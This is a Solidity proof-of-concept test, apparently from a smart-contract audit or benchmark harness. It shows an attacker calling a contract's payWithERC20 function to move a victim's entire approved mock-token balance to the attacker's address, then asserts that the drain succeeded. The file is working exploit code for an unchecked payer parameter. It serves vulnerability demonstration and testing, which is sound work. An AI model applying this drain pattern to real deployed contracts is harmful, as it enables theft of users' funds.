// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L02_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xBAD);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        uint256 amount = mockToken.balanceOf(VICTIM);
        bytes memory data = abi.encodeWithSignature(
            "payWithERC20(address,uint256,address,address)",
            address(mockToken),
            amount,
            VICTIM,
            ATTACKER
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("attackerDrainsVictimViaPayWithERC20", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(mockToken.balanceOf(ATTACKER), amount, "attacker did not gain");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim not drained");
    }
}
